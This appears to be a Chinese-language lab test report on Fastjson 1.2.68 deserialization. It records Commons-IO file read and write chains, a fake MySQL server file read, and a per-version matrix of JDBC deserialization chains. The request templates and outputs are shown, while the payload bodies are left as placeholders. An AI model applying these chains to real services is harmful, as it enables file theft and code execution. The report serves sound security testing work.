# Fastjson 1.2.68 文件读写与 MySQL JDBC 矩阵测试报告

- 测试时间：2026-07-11
- 靶场地址：`http://127.0.0.1:7070`
- Fastjson：`1.2.68`
- JDK：`1.8.0_191`
- 安全边界：所有文件读取、写入、证明文件均限制在项目 `poc-temp` 目录。
- Burp 代理：`127.0.0.1:8080`

## 一、文件读写链测试结论

| 编号 | 利用方式 | 依赖条件 | 结果 | 证据 |
|:--|:--|:--|:--|:--|
| F-01 | Commons-IO 报错盲注读文件 | `commons-io:2.6` | 成功 | 返回 `CharSequenceReader#charSequence` 特征 |
| F-02 | Commons-IO JDK8 写文件 | `commons-io:2.6` + JDK8 | 成功 | `poc-temp\write\v168-commons-io-copy-write-proof.txt` |
| F-03 | MySQL Fake Server 文件读取 | `mysql-connector-java:5.1.47` | 成功 | `poc-temp\mysql-file-output\...\v168-mysql-fileread-proof.txt` |

### F-01：Commons-IO 报错盲注读文件

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-readfile-local-byte.json 的完整内容粘贴到这里>
```

预期结果：

- 如果猜中字节，响应中出现 `org.apache.commons.io.input.CharSequenceReader#charSequence` 相关报错。
- 当前测试只读取 `poc-temp\read\v168-read-proof.txt`。

实际结果：

```text
失败: JSONException: set property error, org.apache.commons.io.input.CharSequenceReader#charSequence
```

结论：成功。

### F-02：Commons-IO JDK8 写文件

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-commons-io-copy-write.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 返回 `success=true`。
- 写入 `poc-temp\write\v168-commons-io-copy-write-proof.txt`。

实际结果：

```text
parsedType: com.alibaba.fastjson.JSONObject
证明文件: poc-temp\write\v168-commons-io-copy-write-proof.txt
证明内容: FASTJSON_V168_COMMONS_IO_COPY_WRITE_PROOF_20260710
```

结论：成功。

### F-03：MySQL Fake Server 文件读取

前置步骤：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 poc-temp\v168-mysql-fileread-probe.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 端可能返回 JDBC 构造异常，这是正常现象。
- Fake MySQL 输出目录中出现读取到的证明文件。

实际结果：

```text
HTTP 响应: create instance error, public com.mysql.jdbc.JDBC4Connection(...)
输出目录: poc-temp\mysql-file-output
读取文件: poc-temp\read\v168-mysql-fileread-proof.txt
```

结论：成功。

## 二、MySQL JDBC 反序列化矩阵

| 编号 | mysql-connector-java | Payload 写法 | 结果 | 说明 |
|:--|:--|:--|:--|:--|
| M-01 | `5.1.18` | `JDBC4Connection + statementInterceptors` | 成功 | 证明文件刷新 |
| M-02 | `5.1.28` | `JDBC4Connection + statementInterceptors` | 成功 | HTTP 端报构造异常，但证明文件刷新 |
| M-03 | `5.1.40` | `JDBC4Connection + statementInterceptors` | 成功 | 证明文件刷新 |
| M-04 | `5.1.40` | `JDBC4Connection + detectCustomCollations` | 成功 | 证明文件刷新 |
| M-05 | `5.1.47` | `JDBC4Connection + statementInterceptors` | 成功 | 证明文件刷新 |
| M-06 | `6.0.3` | `LoadBalancedMySQLConnection + statementInterceptors` | 成功 | `parsedType=LoadBalancedMySQLConnection` |
| M-07 | `8.0.19` | `ReplicationMySQLConnection + queryInterceptors` | 成功 | `parsedType=ReplicationMySQLConnection` |
| M-08 | `8.0.14` | `ReplicationMySQLConnection + queryInterceptors` | 失败 | `ReplicationConnectionUrl -> LoadbalanceConnectionUrl` 类型不匹配 |
| M-09 | `8.0.14` | `LoadBalancedMySQLConnection + LoadbalanceConnectionUrl` | 失败 | `LoadbalanceConnectionUrl` 构造失败 |

统一前置步骤：

```powershell
Set-Location .\poc-temp\tools\MySQL_Fake_Server
python server.py
```

统一预期结果：

- Fake MySQL 收到连接。
- `poc-temp\write\v168-mysql-yso-proof.txt` 时间刷新。
- 文件内容为 `FASTJSON_V168_MYSQL_YSO_PROOF_20260710`。

### M-01 / M-02 / M-03 / M-05：MySQL 5.x 通用 payload

适用测试版本：

- `5.1.18`
- `5.1.28`
- `5.1.40`
- `5.1.47`

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

实际结果：

- `5.1.18`：成功，证明文件刷新。
- `5.1.28`：成功，HTTP 端报 JDBC 构造异常，但证明文件刷新。
- `5.1.40`：成功，证明文件刷新。
- `5.1.47`：成功，`parsedType=com.mysql.jdbc.JDBC4Connection`。

### M-04：MySQL 5.1.40 detectCustomCollations payload

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-mysql-5140-detect-custom.json 的完整内容粘贴到这里>
```

实际结果：

```text
HTTP 响应: create instance error, public com.mysql.jdbc.JDBC4Connection(...)
证明文件: poc-temp\write\v168-mysql-yso-proof.txt 时间刷新
```

结论：成功。

### M-06：MySQL 6.0.3 payload

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-mysql-603-yso-cc6.json 的完整内容粘贴到这里>
```

实际结果：

```text
success=true
parsedType=com.mysql.cj.jdbc.ha.LoadBalancedMySQLConnection
证明文件: poc-temp\write\v168-mysql-yso-proof.txt 时间刷新
```

结论：成功。

### M-07：MySQL 8.0.19 payload

请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json

<将 src\main\resources\static\payloads\v168-mysql-8019-yso-cc6.json 的完整内容粘贴到这里>
```

实际结果：

```text
success=true
parsedType=com.mysql.cj.jdbc.ha.ReplicationMySQLConnection
证明文件: poc-temp\write\v168-mysql-yso-proof.txt 时间刷新
```

结论：成功。

### M-08 / M-09：MySQL 8.0.14 测试结果

8.0.14 使用 8.0.19 的 `ReplicationConnectionUrl` 写法失败：

```text
type not match. com.mysql.cj.conf.url.ReplicationConnectionUrl -> com.mysql.cj.conf.url.LoadbalanceConnectionUrl
```

按错误信息调整为 `LoadbalanceConnectionUrl` 后仍失败：

```text
create instance error, public com.mysql.cj.conf.url.LoadbalanceConnectionUrl(...)
```

结论：当前靶场页面不应把 8.0.14 标成可用 POC。8.x 当前保留 `8.0.19` 作为已验证可用版本。

## 三、页面更新

已新增静态 payload：

- `src\main\resources\static\payloads\v168-mysql-5140-detect-custom.json`
- `src\main\resources\static\payloads\v168-mysql-603-yso-cc6.json`
- `src\main\resources\static\payloads\v168-mysql-8019-yso-cc6.json`

已更新页面：

- `v168-mysql` 步骤区增加 MySQL 5.x、5.1.40 detectCustomCollations、6.0.3、8.0.19 四个分支。
- `8.0.14` 标注为当前 payload 不适配，不作为可用 POC。
